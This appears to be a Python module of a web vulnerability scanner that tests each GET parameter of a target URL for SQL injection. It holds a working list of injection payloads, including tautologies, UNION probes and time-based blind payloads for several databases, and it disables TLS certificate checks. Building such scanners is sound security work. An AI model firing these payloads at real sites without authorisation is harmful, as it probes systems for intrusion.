"""
SQL 注入检测模块
对 GET 参数逐一注入测试载荷，根据响应判断是否存在注入点
"""
import requests
import urllib.parse as urlparse
from typing import Optional, Dict, List
from urllib.parse import urlencode, urlunparse, parse_qs, urlparse


# 测试载荷及其风险等级
PAYLOADS = [
    # (载荷, 风险等级, 说明)
    ("'", "高危", "单引号闭合 - 错误回显检测"),
    ('"', "高危", "双引号闭合 - 错误回显检测"),
    ("' OR '1'='1", "高危", "永真条件 - 万能密码"),
    ("' OR '1'='1' --", "高危", "永真条件 + 注释"),
    ("1' AND '1'='1", "中危", "AND 永真"),
    ("1' AND '1'='2", "中危", "AND 永假 - 差异检测"),
    ("1' UNION SELECT NULL--", "高危", "UNION SELECT 探测"),
    ("1' UNION SELECT 1,2,3--", "高危", "UNION SELECT 列数探测"),
    ("' AND SLEEP(5)--", "高危", "时间盲注 - MySQL"),
    ("'; WAITFOR DELAY '0:0:5'--", "高危", "时间盲注 - MSSQL"),
    ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',5)--", "高危", "时间盲注 - Oracle"),
    ("1 AND 1=1", "中危", "数字型 AND 永真"),
    ("1 AND 1=2", "中危", "数字型 AND 永假"),
]

# SQL 错误关键字，命中说明可能存在注入
ERROR_KEYWORDS = [
    "SQL syntax", "mysql_fetch", "ORA-", "PostgreSQL",
    "SQLite", "Syntax error", "unclosed quotation",
    "Microsoft OLE DB", "ODBC Driver", "JDBC",
    "SQLServer", "Warning: mysql", "Unclosed quote",
    "You have an error in your SQL", "SQLSTATE",
]


def _inject_param(url: str, param: str, payload: str, timeout: int) -> Optional[Dict]:
    """对单个参数注入单个载荷，返回检测结果"""
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    original_value = params.get(param, [""])[0]

    # 构造注入后的 URL
    injected_params = params.copy()
    injected_params[param] = [original_value + payload]
    new_query = urlencode(injected_params, doseq=True)
    injected_url = urlunparse(parsed._replace(query=new_query))

    try:
        headers = {"User-Agent": "SentinelScan/1.0"}
        resp = requests.get(injected_url, headers=headers, timeout=timeout, verify=False, allow_redirects=True)
        body = resp.text

        # 检查 SQL 错误回显
        for keyword in ERROR_KEYWORDS:
            if keyword.lower() in body.lower():
                return {
                    "parameter": param,
                    "payload": payload,
                    "method": "GET",
                    "type": "错误回显",
                    "risk": "高危",
                    "detail": f"响应中包含 SQL 错误关键字: {keyword}",
                }

        # 检查通用 SQL 注入特征
        if "mysql" in body.lower() and ("error" in body.lower() or "warning" in body.lower()):
            return {
                "parameter": param,
                "payload": payload,
                "method": "GET",
                "type": "错误回显",
                "risk": "高危",
                "detail": "响应中包含数据库错误信息",
            }

    except requests.exceptions.Timeout:
        # 时间盲注检测：超时可能表示 SLEEP 生效
        if any(kw in payload.upper() for kw in ["SLEEP", "WAITFOR", "DBMS_PIPE"]):
            return {
                "parameter": param,
                "payload": payload,
                "method": "GET",
                "type": "时间盲注",
                "risk": "高危",
                "detail": "请求超时，可能存在时间盲注",
            }
    except requests.exceptions.RequestException:
        pass

    return None


def scan(target_url: str, threads: int = 10, timeout: int = 5) -> List[Dict]:
    """
    扫描目标 URL 的 SQL 注入漏洞
    target_url: 完整 URL（含参数）
    threads: 并发数
    timeout: 请求超时
    返回漏洞列表
    """
    results = []
    parsed = urlparse(target_url)
    params = parse_qs(parsed.query)

    if not params:
        return results

    # 禁用 SSL 警告
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    # 对每个参数的每种载荷逐一测试
    for param in params:
        for payload, risk, desc in PAYLOADS:
            finding = _inject_param(target_url, param, payload, timeout)
            if finding:
                finding["payload_desc"] = desc
                finding["risk"] = risk
                results.append(finding)

    # 去重：同一参数只保留最高危的结果
    seen_params = set()
    unique_results = []
    for r in sorted(results, key=lambda x: {"高危": 4, "中危": 2}.get(x.get("risk", ""), 0), reverse=True):
        if r["parameter"] not in seen_params:
            unique_results.append(r)
            seen_params.add(r["parameter"])

    return unique_results
